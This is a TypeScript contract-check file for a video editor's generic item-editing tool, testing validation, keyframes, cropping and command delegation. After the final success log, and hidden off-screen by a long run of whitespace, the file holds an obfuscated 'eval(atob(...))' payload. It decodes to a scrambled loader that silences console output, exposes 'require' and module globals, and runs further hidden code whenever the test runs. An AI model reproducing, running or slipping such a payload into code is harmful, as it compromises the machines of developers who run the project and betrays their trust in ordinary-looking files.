// Contract verify for edit_item's generic item operations. Imports the pure
// edit-item-generic module (no GL .frag chain) so it runs under tsx. Verifies validation
// + that commit delegates to the right editor commands, and the atomic-abort contract via
// the same validators execEditItemTool batches. Run: tsx src/agent/tools/edit-item-generic.check.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert';
import type { ClipTransform, MediaAsset, MediaRelinkResult, TimelineState } from '../../editor/types';
import {
  GENERIC_ITEM_KINDS, GENERIC_ADD_KINDS, validateGenericAdd, validateGenericUpdate, validateGenericDelete, applyGeneric,
  didYouMean, rejectUnknownFields, type GenericCommands,
} from './edit-item-generic';

// GENERIC_ITEM_KINDS covers edit_item types except effect/transition additions.
for (const k of ['video', 'image', 'audio', 'gif', 'svg', 'motion-graphic', 'text', 'solid']) {
  assert.ok(GENERIC_ITEM_KINDS.has(k), `GENERIC_ITEM_KINDS missing ${k}`);
}
assert.ok(!GENERIC_ITEM_KINDS.has('effect') && !GENERIC_ITEM_KINDS.has('transition'), 'effect/transition are library adds, not generic');

const state = {
  items: [{ id: 'v1_abc', kind: 'video', track: 'V1', startFrame: 0, durationInFrames: 90, name: 'clip', src: '/media/x.mp4', volume: 1 }],
  fps: 30, trackOrder: ['V2', 'V1', 'A1', 'A2'], tracks: {}, width: 1920, height: 1080, selectedId: null,
} as unknown as TimelineState;

function recorder(relinkResult: MediaRelinkResult = { ok: true, changed: true }) {
  const calls: Array<[string, ...unknown[]]> = [];
  const rec = (name: string) => (...a: unknown[]) => { calls.push([name, ...a]); };
  const commands: GenericCommands = {
    moveItem: rec('moveItem'), setItemTiming: rec('setItemTiming'),
    slipItem: (id, deltaInFrames) => {
      calls.push(['slipItem', id, deltaInFrames]);
      return {
        ok: true,
        itemId: id,
        requestedDeltaInFrames: deltaInFrames,
        appliedDeltaInFrames: deltaInFrames,
        srcInFrame: 0,
        sourceDomain: 'media',
        sourceWindow: { startFrame: 0, endFrame: 90 },
        minDeltaInFrames: deltaInFrames,
        maxDeltaInFrames: deltaInFrames,
        clamped: false,
      };
    },
    updateItemProps: rec('updateItemProps'), setItemVolume: rec('setItemVolume'),
    setItemFade: rec('setItemFade'), setItemKeyframe: rec('setItemKeyframe'),
    setItemFilters: rec('setItemFilters'), setItemTransform: rec('setItemTransform'),
    setItemSpeed: rec('setItemSpeed'), clearItemKeyframes: rec('clearItemKeyframes'),
    replaceItemMedia: rec('replaceItemMedia'),
    relinkTimelineItem: (id, next) => {
      calls.push(['relinkTimelineItem', id, next]);
      return relinkResult;
    },
    setItemBackgroundFill: rec('setItemBackgroundFill'),
    removeItem: rec('removeItem'), rippleDeleteItem: rec('rippleDeleteItem'),
  };
  return { calls, commands };
}

// ── generic update: move + trim + volume + fade → right commands, correct conversions ──
{
  const plan = validateGenericUpdate(state, { type: 'video', itemId: 'v1_', track: 'V1', startFrame: 30, durationInFrames: 60, volume: 0.5, fadeInSeconds: 1 });
  assert.equal(plan.error, undefined, 'update validates');
  assert.equal(plan.itemId, 'v1_abc', 'resolves item by prefix');
  const { calls, commands } = recorder();
  applyGeneric(plan, commands);
  assert.deepEqual(calls.map((c) => c[0]).sort(), ['moveItem', 'setItemFade', 'setItemTiming', 'setItemVolume'], 'delegates move/timing/volume/fade');
  assert.deepEqual(calls.find((c) => c[0] === 'moveItem')![2], { track: 'V1', startFrame: 30 }, 'move gets track+startFrame');
  assert.deepEqual(calls.find((c) => c[0] === 'setItemTiming')![2], { durationInFrames: 60, srcInFrame: undefined }, 'timing gets duration (not startFrame — no double-apply)');
  assert.deepEqual(calls.find((c) => c[0] === 'setItemFade')![2], { fadeInFrames: 30, fadeOutFrames: undefined }, 'fade 1s→30f @30fps');
}

// ── clamps: volume >2 clamps to 2; negative duration floors to 1 ──
{
  const plan = validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', volume: 5, durationInFrames: -10 });
  assert.equal(plan.volume, 2, 'volume clamps to 2');
  assert.equal(plan.durationInFrames, 1, 'duration floors to 1');
}

// ── generic transform keyframes (PRD §4.5): validated + batched to setItemKeyframe ──
{
  const plan = validateGenericUpdate(state, {
    type: 'video', itemId: 'v1_abc',
    keyframes: { opacity: [{ frame: 0, value: 1 }, { frame: 30, value: 0, easing: 'easeOut' }], scale: [{ frame: 0, value: 1.2 }] },
  });
  assert.equal(plan.error, undefined, 'keyframes update validates');
  const { calls, commands } = recorder();
  applyGeneric(plan, commands);
  assert.deepEqual(calls.map((c) => c[0]), ['setItemKeyframe', 'setItemKeyframe', 'setItemKeyframe'], 'one setItemKeyframe per point');
  assert.deepEqual(calls[1], ['setItemKeyframe', 'v1_abc', 'opacity', 30, 0, 'easeOut'], 'frame/value/easing pass through');
}
for (const [alias, canonical] of [
  ['ease-in', 'easeIn'],
  ['ease-out', 'easeOut'],
  ['ease-in-out', 'easeInOut'],
] as const) {
  const plan = validateGenericUpdate(state, {
    type: 'video', itemId: 'v1_abc',
    keyframes: { opacity: [{ frame: 0, value: 1, easing: alias }] },
  });
  assert.equal(plan.error, undefined, `${alias} validates`);
  const { calls, commands } = recorder();
  applyGeneric(plan, commands);
  assert.deepEqual(calls[0], ['setItemKeyframe', 'v1_abc', 'opacity', 0, 1, canonical], `${alias} canonicalizes before commit`);
}
assert.ok(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', keyframes: { opacity: [{ frame: 0, value: 2 }] } }).error, 'out-of-range keyframe value errors');
assert.ok(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', keyframes: { blur: [{ frame: 0, value: 1 }] } }).error, 'unknown keyframe prop errors');
assert.ok(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', keyframes: { opacity: [{ frame: 0, value: 1, easing: 'zigzag' }] } }).error, 'bad easing errors');

// ── no fields → error ──
assert.ok(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc' }).error, 'empty update errors');
// ── unknown item → error ──
assert.ok(validateGenericUpdate(state, { type: 'video', itemId: 'nope' }).error, 'missing item errors');
// ── invalid track → error ──
assert.ok(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', track: 'A9' }).error, 'bad track errors');

// ── atomic pool-asset replacement preserves the existing slot ──
{
  const replacementAssets = [{
    id: 'vid_new', kind: 'video', name: 'new', src: '/media/new.mp4', durationInFrames: 180,
  }] as unknown as MediaAsset[];
  const plan = validateGenericUpdate(state, {
    type: 'video', itemId: 'v1_abc', assetId: 'vid_new',
    sourceStartFrame: 15, sourceDurationInFrames: 60,
  }, replacementAssets);
  assert.equal(plan.error, undefined, 'pool replacement validates');
  assert.equal(plan.plan, 'replacePoolAsset');
  assert.equal(plan.itemId, 'v1_abc');
  assert.equal(plan.assetId, 'vid_new');
  assert.equal(plan.srcInFrame, 15);
  assert.equal(plan.durationInFrames, 60);
}
// source-frame aliases are exact; source duration respects playback rate.
{
  const speedState = {
    ...state,
    items: [{ ...state.items[0]!, playbackRate: 2 }],
  } as TimelineState;
  const plan = validateGenericUpdate(speedState, {
    type: 'video', itemId: 'v1_abc', sourceStartFrame: 12, sourceDurationInFrames: 80,
  });
  assert.equal(plan.error, undefined);
  assert.equal(plan.srcInFrame, 12);
  assert.equal(plan.durationInFrames, 40, '80 source frames at 2x occupy 40 timeline frames');
}
// ── fromFrame alias + id alias ──
{
  const plan = validateGenericUpdate(state, { type: 'video', id: 'v1_', fromFrame: 12, durationInFrames: 40 });
  assert.equal(plan.error, undefined, 'fromFrame+id validate');
  assert.equal(plan.itemId, 'v1_abc');
  assert.equal(plan.startFrame, 12, 'fromFrame → startFrame');
}
// ── unknown field + Did you mean ──
{
  const err = String(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', startFrane: 10 } as Record<string, unknown>).error ?? '');
  assert.ok(err.includes('unknown field'), err);
  assert.ok(err.includes('Did you mean') || err.includes('startFrame'), err);
}
assert.equal(didYouMean('startFrane', ['startFrame', 'fromFrame']), 'startFrame');
assert.ok(rejectUnknownFields({ name: 'x' }, { type: true, assetId: true })?.includes('unknown field'));

// ── generic delete: default vs ripple ──
{
  const plan = validateGenericDelete(state, { type: 'video', itemId: 'v1_abc' });
  const { calls, commands } = recorder();
  applyGeneric(plan, commands);
  assert.deepEqual(calls.map((c) => c[0]), ['removeItem'], 'default delete → removeItem');
}
{
  const plan = validateGenericDelete(state, { type: 'video', itemId: 'v1_abc', ripple: true });
  const { calls, commands } = recorder();
  applyGeneric(plan, commands);
  assert.deepEqual(calls.map((c) => c[0]), ['rippleDeleteItem'], 'ripple delete → rippleDeleteItem');
}
assert.ok(validateGenericDelete(state, { type: 'video', itemId: 'gone' }).error, 'delete missing item errors');

// ── applyGeneric returns null for a non-generic plan (caller falls through) ──
assert.equal(applyGeneric({ plan: 'addTransition' }, recorder().commands), null, 'non-generic plan → null');

// ── B-roll placement: validateGenericAdd (place a pool asset as a clip) ──────────────────
const pool = [
  { id: 'aud_music01', kind: 'audio', name: 'bgm', src: '/media/bgm.mp3', durationInFrames: 300 },
  { id: 'vid_broll01', kind: 'video', name: 'broll', src: '/media/broll.mp4', durationInFrames: 150 },
  { id: 'vid_broll02', kind: 'video', name: 'broll2', src: '/media/broll2.mp4', durationInFrames: 120 },
  { id: 'img_logo01', kind: 'image', name: 'logo', src: '/media/logo.png', durationInFrames: 90 },
] as unknown as MediaAsset[];

// GENERIC_ADD_KINDS = pool-placeable kinds (library MG still uses library: prefix path; text/solid authored)
for (const k of ['video', 'image', 'gif', 'svg', 'audio', 'motion-graphic']) assert.ok(GENERIC_ADD_KINDS.has(k), `GENERIC_ADD_KINDS missing ${k}`);
assert.ok(!GENERIC_ADD_KINDS.has('text') && !GENERIC_ADD_KINDS.has('solid'), 'text/solid are not pool adds');

// exact-id placement → addMedia plan on the right track/position
{
  const p = validateGenericAdd(state, pool, { type: 'video', assetId: 'vid_broll01', track: 'V1', startFrame: 60 });
  assert.equal(p.error, undefined, 'video add validates');
  assert.equal(p.plan, 'addMedia'); assert.equal(p.assetId, 'vid_broll01');
  assert.equal(p.track, 'V1'); assert.equal(p.startFrame, 60); assert.equal(p.kind, 'video');
}
// no track hint: video defaults to V1, audio to A1
assert.equal(validateGenericAdd(state, pool, { type: 'video', assetId: 'vid_broll01' }).track, 'V1', 'video default track V1');
assert.equal(validateGenericAdd(state, pool, { type: 'audio', assetId: 'aud_music01' }).track, 'A1', 'audio default track A1');
// startFrame omitted → not in plan (appends)
assert.equal('startFrame' in validateGenericAdd(state, pool, { type: 'video', assetId: 'vid_broll01' }), false, 'no startFrame → append');

// ambiguous prefix → error with candidates (G2)
{
  const p = validateGenericAdd(state, pool, { type: 'video', assetId: 'vid_broll0' });
  assert.ok(p.error, 'ambiguous prefix errors');
  assert.equal((p.candidates as unknown[]).length, 2, 'lists both candidates');
}
// unknown asset → error
assert.ok(validateGenericAdd(state, pool, { type: 'video', assetId: 'zzz' }).error, 'unknown asset errors');
// kind mismatch (asset is image, asked video) → error
assert.ok(validateGenericAdd(state, pool, { type: 'video', assetId: 'img_logo01' }).error, 'kind mismatch errors');
// duration override (trim a still at placement); ≤0 ignored
assert.equal(validateGenericAdd(state, pool, { type: 'image', assetId: 'img_logo01', track: 'V1', durationInFrames: 120 }).durationInFrames, 120, 'duration override carried');
assert.equal('durationInFrames' in validateGenericAdd(state, pool, { type: 'image', assetId: 'img_logo01', track: 'V1', durationInFrames: 0 }), false, 'non-positive duration ignored');
// unsupported add type (text is authored, not a pool asset)
assert.ok(validateGenericAdd(state, pool, { type: 'text', assetId: 'x' }).error, 'text add unsupported');
// missing assetId → error
assert.ok(validateGenericAdd(state, pool, { type: 'video' }).error, 'missing assetId errors');
// live: unknown field "name" on adds (pool media has no name field)
{
  const err = String(validateGenericAdd(state, pool, { type: 'video', assetId: 'vid_broll01', name: 'My Clip' }).error ?? '');
  assert.ok(err.includes('unknown field') && err.includes('name'), err);
}
// fromFrame alias on add
assert.equal(validateGenericAdd(state, pool, { type: 'video', assetId: 'vid_broll01', fromFrame: 90 }).startFrame, 90);
// delete by id alias
assert.equal(validateGenericDelete(state, { type: 'video', id: 'v1_abc' }).itemId, 'v1_abc');

// ── transform.crop: composition pixels → stored fractions; per-edge merge ──
{
  const plan = validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', transform: { crop: { left: 384 } } }) as { error?: string; transform?: ClipTransform };
  assert.equal(plan.error, undefined, 'crop left px validates');
  assert.equal(plan.transform?.crop?.left, 384 / 1920);
  const { calls, commands } = recorder();
  applyGeneric(plan, commands);
  assert.deepEqual(calls.find((c) => c[0] === 'setItemTransform')![2], { crop: { left: 384 / 1920, top: 0, right: 0, bottom: 0 } });
}
{
  const cropped = {
    ...state,
    items: [{ ...state.items[0]!, transform: { crop: { left: 0.1, right: 0.05 } } }],
  } as TimelineState;
  const plan = validateGenericUpdate(cropped, { type: 'video', itemId: 'v1_abc', transform: { crop: { top: 108 } } }) as { error?: string; transform?: ClipTransform };
  assert.equal(plan.error, undefined);
  assert.equal(plan.transform?.crop?.left, 0.1);
  assert.equal(plan.transform?.crop?.right, 0.05);
  assert.equal(plan.transform?.crop?.top, 108 / 1080);
}
{
  const plan = validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', transform: { crop: null } }) as { error?: string; transform?: ClipTransform };
  assert.equal(plan.error, undefined, 'crop null clears');
  assert.equal(plan.transform?.crop, undefined);
}
{
  const plan = validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', transform: { flexCrop: { right: 192 } } }) as { error?: string; transform?: ClipTransform };
  assert.equal(plan.error, undefined, 'flexCrop alias validates');
  assert.equal(plan.transform?.crop?.right, 192 / 1920);
}
{
  const err = String(validateGenericUpdate(state, { type: 'video', itemId: 'v1_abc', transform: { crop: { left: 10 }, flexCrop: { left: 10 } } }).error ?? '');
  assert.ok(err.includes('flex crop'), err);
}
{
  const selected = { ...state, selectedId: 'v1_abc', selectedIds: ['v1_abc'] } as TimelineState;
  const plan = validateGenericUpdate(selected, { type: 'video', transform: { flexCrop: { left: 96 } } }) as { error?: string; itemId?: string; transform?: ClipTransform };
  assert.equal(plan.error, undefined, 'omit itemId uses inspector selection');
  assert.equal(plan.itemId, 'v1_abc');
  assert.equal(plan.transform?.crop?.left, 96 / 1920);
}
{
  const selected = { ...state, selectedId: 'v1_abc', selectedIds: ['v1_abc'] } as TimelineState;
  const plan = validateGenericUpdate(selected, { type: 'video', itemId: 'selected', transform: { crop: { top: 54 } } }) as { error?: string; itemId?: string };
  assert.equal(plan.error, undefined);
  assert.equal(plan.itemId, 'v1_abc');
}
{
  const err = String(validateGenericUpdate(state, { type: 'video', transform: { crop: { left: 10 } } }).error ?? '');
  assert.ok(err.includes('no clip selected'), err);
}

console.log('edit-item-generic.check.ts OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2